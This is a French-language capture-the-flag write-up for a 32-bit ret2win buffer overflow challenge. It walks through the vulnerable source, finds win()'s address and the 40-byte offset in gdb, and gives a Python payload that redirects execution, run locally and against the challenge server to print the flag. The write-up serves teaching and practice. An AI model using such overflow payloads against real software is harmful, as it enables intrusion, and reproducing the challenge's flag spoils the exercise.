# Buffer overflow I — CylabAcademy (Reverse / Pwn)

**Catégorie** : Reverse Engineering
**Date**: 28/12/26
**Technique** : ret2win
**Binaire** : `vuln` (ELF 32 bits, sans symboles de debug)
**Fichiers fournis** : `vuln`, `vuln.c`

## 1. Comprendre le code source

```c
#define BUFSIZE 32
#define FLAGSIZE 64

void win() {
  char buf[FLAGSIZE];
  FILE *f = fopen("flag.txt","r");
  ...
  fgets(buf, FLAGSIZE, f);
  printf(buf);
}

void vuln(){
  char buf[BUFSIZE];
  gets(buf);
  ...
}

int main(int argc, char **argv){
  ...
  vuln();
  return 0;
}
```

Point essentiel : `win()` affiche le flag, mais **`main()` ne l'appelle jamais**. En revanche `vuln()` utilise `gets()`, une fonction non bornée, sur un buffer de 32 octets. Le but n'est donc pas de forcer une variable à une valeur précise (comme dans un challenge classique), mais de **rediriger l'exécution vers `win()`** en écrasant l'adresse de retour de `vuln()`. C'est la technique **ret2win**.

## 2. Trouver l'adresse de win()

```bash
gdb -q vuln
(gdb) info address win
Symbol "win" is at 0x80491e6 in a file compiled without debugging.
```

→ `win()` commence à `0x080491e6`.

## 3. Trouver l'offset jusqu'à l'adresse de retour

```bash
(gdb) disas vuln
...
lea eax,[ebp-0x28]
push eax
call gets@plt
```

`lea eax,[ebp-0x28]` donne la position du buffer par rapport à `ebp` : **40 octets** (`0x28`) séparent le début du buffer du `saved ebp`.

En 32 bits, la pile d'une fonction est organisée ainsi :

```
ebp-0x28 ┌──────────────┐  ← début de buf (rempli par gets)
         │  40 octets    │
         │  de bourrage  │
ebp      ├──────────────┤  ← saved ebp (4 octets, valeur peu importante)
ebp+0x4  ├──────────────┤  ← adresse de retour ← c'est elle qu'on écrase
```

Donc il faut :
- 40 octets de remplissage pour atteindre `saved ebp`,
- 4 octets quelconques pour écraser `saved ebp`,
- puis l'adresse de `win()` pour écraser l'adresse de retour.

## 4. Construire le payload

`0x080491e6` doit être écrit en **little-endian** (architecture x86), donc octet de poids faible en premier : `\xe6\x91\x04\x08`.

```python
import sys

payload = b'A' * 40                  # bourrage jusqu'à saved ebp
payload += b'B' * 4                  # écrase saved ebp (valeur sans importance)
payload += b'\xe6\x91\x04\x08'       # adresse de win() en little-endian

sys.stdout.buffer.write(payload + b'\n')
```

## 5. Validation en local

```bash
$ python3 solution.py | ./vuln
Please enter your string:
Okay, time to return... Fingers Crossed... Jumping to 0x80491e6
Please create 'flag.txt' in this directory with your own debugging flag.
```

Le programme affiche lui-même l'adresse vers laquelle il va sauter juste avant le `ret` : `0x80491e6`, qui correspond exactement à `win()`. Le message `Please create 'flag.txt'...` confirme que `win()` s'exécute bien — il échoue juste à ouvrir le fichier, absent en local.

## 6. Exploitation sur le serveur distant

```bash
$ python3 solution.py | nc xebec.cylabacademy.net 33763
Please enter your string:
Okay, time to return... Fingers Crossed... Jumping to 0x80491e6
academy{addr3ss3s_ar3_3asy_55971759}
```

## Résumé de la méthode

1. Repérer que `win()` n'est jamais appelée normalement → piste ret2win.
2. Récupérer l'adresse de `win()` avec `info address win`.
3. Désassembler `vuln()` pour trouver l'offset entre le buffer et `saved ebp` (ici 40 octets).
4. Construire le payload : bourrage + 4 octets pour `saved ebp` + adresse de `win()` en little-endian.
5. Valider en local (le binaire affiche l'adresse de retour avant de sauter), puis rejouer sur le serveur distant pour récupérer le flag.
